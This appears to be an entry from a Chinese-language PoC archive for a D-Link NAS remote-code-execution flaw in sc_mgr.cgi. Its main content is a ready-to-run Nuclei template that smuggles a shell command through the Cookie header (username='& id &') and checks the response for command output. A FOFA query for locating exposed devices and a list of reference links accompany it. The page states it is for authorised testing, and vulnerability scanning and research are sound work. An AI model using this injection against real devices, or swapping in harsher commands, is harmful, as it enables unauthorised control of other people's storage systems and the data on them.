---
title: 'dlink-nas-rce: D-Link NAS `sc_mgr.cgi` - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: d-link
product: D-LinkNAS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/dlink/dlink-nas-rce.yaml
biupoc_url: https://poc.biu.life/ti/CPdmPtM3xveAeQgGQWLEF83r2tbv9imA0zOsfk_7dse4ZhEcQZjakCrr9NrQbr96bc79ycsokr5XwabxQ0aViHSemyQVQCjzOQnC-xL-z1q1KaTP
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/dlink/dlink-nas-rce.yaml
- https://pentest-tools.com/vulnerabilities-exploits/d-link-nas-sc-mgrcgi-remote-code-execution_25825
- https://github.com/X-Projetion/CVE-2024-3273-D-Link-Remote-Code-Execution-RCE
- https://www.greynoise.io/blog/cve-2024-3273-d-link-nas-rce-exploited-in-the-wild
- https://www.crowdsec.net/blog/exploit-attacks-dlink-nas-cve-2024-3273
- https://www.runzero.com/blog/d-link/
- https://nvd.nist.gov/vuln/detail/CVE-2024-3273
- https://supportannouncement.us.dlink.com/security/publication.aspx?name=SAP10383
- https://github.com/passwa11/CVE-2024-3273
- https://www.bleepingcomputer.com/news/security/critical-rce-bug-in-92-000-d-link-nas-devices-now-exploited-in-attacks/
- https://www.darkreading.com/cloud-security/92k-dlink-nas-critical-command-injection-bug
- https://www.cyfirma.com/research/cve-2024-10914-a-critical-vulnerability-in-d-link-nas-devices/
---

# dlink-nas-rce: D-Link NAS `sc_mgr.cgi` - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/CPdmPtM3xveAeQgGQWLEF83r2tbv9imA0zOsfk_7dse4ZhEcQZjakCrr9NrQbr96bc79ycsokr5XwabxQ0aViHSemyQVQCjzOQnC-xL-z1q1KaTP) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：D-LinkNAS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The D-Link NAS interface sc_mgr.cgi contains a command execution vulnerability that allows attackers to execute arbitrary commands on the device, potentially leading to unauthorized access or control over the system.

## PoC

```yaml
id: dlink-nas-rce

info:
  name: D-Link NAS `sc_mgr.cgi` - Remote Code Execution
  author: adeljck
  severity: critical
  description: |
    The D-Link NAS interface sc_mgr.cgi contains a command execution vulnerability that allows attackers to execute arbitrary commands on the device, potentially leading to unauthorized access or control over the system.
  remediation: |
    To remediate this vulnerability, ensure that the device firmware is updated to the latest version provided by the manufacturer. Additionally, consider implementing network segmentation and firewall rules to restrict unauthorized access to the device.
  classification:
    cwe-id: CWE-78
  metadata:
    verified: true
    max-request: 1
    fofa-query: 'body="/cgi-bin/login_mgr.cgi" && body="cmd=cgi_get_ssl_info"'
  tags: dlink,nas,rce,vuln

http:
  - raw:
      - |
        GET /cgi-bin/sc_mgr.cgi?cmd=SC_Get_Info HTTP/1.1
        Host: {{Hostname}}
        Cookie: username='& id &';

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - "uid=([0-9(a-z)]+) gid=([0-9(a-z)]+)"
          - "404 not found"
        condition: and

      - type: status
        status:
          - 200
# digest: 490a0046304402203ba60e3a4299beecc979f9ec6488b172d54e0895f1f4d9fbdd3ccc2ad4de863c0220786a8d15dc697ed79261fbfdf050016eb7b81a667a2a456404e0a9ed88d0a8ef:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_dlink-nas-rce-d-link-nas-sc-mgr-cgi-remote-code-execution.yaml`](../../pocs/2025/2025_dlink-nas-rce-d-link-nas-sc-mgr-cgi-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/dlink/dlink-nas-rce.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/dlink/dlink-nas-rce.yaml
- https://pentest-tools.com/vulnerabilities-exploits/d-link-nas-sc-mgrcgi-remote-code-execution_25825
- https://github.com/X-Projetion/CVE-2024-3273-D-Link-Remote-Code-Execution-RCE
- https://www.greynoise.io/blog/cve-2024-3273-d-link-nas-rce-exploited-in-the-wild
- https://www.crowdsec.net/blog/exploit-attacks-dlink-nas-cve-2024-3273
- https://www.runzero.com/blog/d-link/
- https://nvd.nist.gov/vuln/detail/CVE-2024-3273
- https://supportannouncement.us.dlink.com/security/publication.aspx?name=SAP10383
- https://github.com/passwa11/CVE-2024-3273
- https://www.bleepingcomputer.com/news/security/critical-rce-bug-in-92-000-d-link-nas-devices-now-exploited-in-attacks/
- https://www.darkreading.com/cloud-security/92k-dlink-nas-critical-command-injection-bug
- https://www.cyfirma.com/research/cve-2024-10914-a-critical-vulnerability-in-d-link-nas-devices/
